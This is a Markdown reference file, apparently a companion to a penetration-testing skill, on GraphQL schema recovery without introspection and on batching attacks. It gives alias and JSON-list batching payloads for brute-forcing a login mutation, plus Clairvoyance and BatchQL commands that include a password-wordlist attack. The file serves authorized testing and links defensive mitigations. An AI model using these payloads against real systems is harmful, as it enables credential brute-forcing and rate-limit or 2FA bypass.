# GraphQL tooling and batching

Companion to the [entry skill](../SKILL.md): schema recovery when introspection is
disabled, batching payload syntax, and the tools that automate both. Batching or
introspection support alone is not a finding — confirm the bounded policy violation
(see the entry skill's evidence threshold).

## 1. Schema recovery without introspection

**Error-based field suggestions.** Send a near-miss field name; many servers reply
with the real candidate:

```json
{"query": "{ usr { id } }"}
```

```json
{"errors": [{"message": "Cannot query field \"usr\" on type \"Query\". Did you mean \"user\" or \"users\"?"}]}
```

Brute-force keywords, field, and type names with a wordlist such as
[graphql-wordlist](https://github.com/Escape-Technologies/graphql-wordlist).
Sources: [PayloadsAllTheThings — GraphQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/GraphQL%20Injection),
[HackTricks — GraphQL](https://hacktricks.wiki/en/pentesting-web/graphql.html)

**Clairvoyance** reconstructs the schema from those suggestions and writes JSON
usable by GraphQL Voyager and InQL:

```bash
pip install clairvoyance
clairvoyance https://target.example/graphql -o schema.json
```

Source: [Clairvoyance repo](https://github.com/nikitastupin/clairvoyance)

**InQL** — Burp extension, current release v6.2.0 (candidate — verify against the
installed version); also a CLI: `python3 inql.py -t <endpoint> -o out.json`.
Tabs: Scanner (auto-generates queries/mutations from an endpoint or local schema
file), Batch Queries, Engine Fingerprinting, Attack Vector Scanner.
Sources: [InQL repo](https://github.com/doyensec/InQL),
[HackTricks — GraphQL](https://hacktricks.wiki/en/pentesting-web/graphql.html)

## 2. Batching payloads

Batching puts many operations in one HTTP request. Documented abuse scenarios:
password/OTP brute-force amplification, rate-limit bypass, 2FA bypass. Support is
an implementation detail — detect before relying on it; BatchQL detects both forms
below.

**JSON list batching** — an array of request bodies in one POST:

```json
[
  {"query": "mutation { login(pass: \"1111\", username: \"bob\") { token } }"},
  {"query": "mutation { login(pass: \"2222\", username: \"bob\") { token } }"}
]
```

**Alias batching** — repeat one field with distinct aliases:

```graphql
mutation {
  login(pass: "1111", username: "bob")
  second: login(pass: "2222", username: "bob")
  third: login(pass: "3333", username: "bob")
  fourth: login(pass: "4444", username: "bob")
}
```

Sources: [PayloadsAllTheThings — GraphQL Batching Attacks](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/GraphQL%20Injection#graphql-batching-attacks),
[HackTricks — Bypassing Rate Limits Using Aliases](https://hacktricks.wiki/en/pentesting-web/graphql.html)

**BatchQL** automates detection and attacks:

```bash
# detect: introspection, schema suggestions, CSRF, both batching forms
python batch.py -e http://target.example/graphql -p 127.0.0.1:8080

# attack: variable-substituted query + wordlist, sent in batches
python batch.py --query login.txt --wordlist passwords.txt \
  -v '{"loginInput":{"email":"admin@example.com","password":"#VARIABLE#"}}' \
  --size 100 -e http://target.example/graphql -p 127.0.0.1:8080
```

Source: [BatchQL repo](https://github.com/assetnote/batchql)

## 3. Evidence and limits

- A server accepting batches is not itself a vulnerability: show the bounded
  policy violation (for example, N candidate attempts all processed in one
  request) with the same requesting identity before reporting.
- Alias and JSON-list support varies by server and library; one form being absent
  does not prove the other is absent — test both per target.
- Defensive mitigations for batching: [OWASP GraphQL Cheat Sheet — Mitigating
  Batching Attacks](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html#mitigating-batching-attacks)
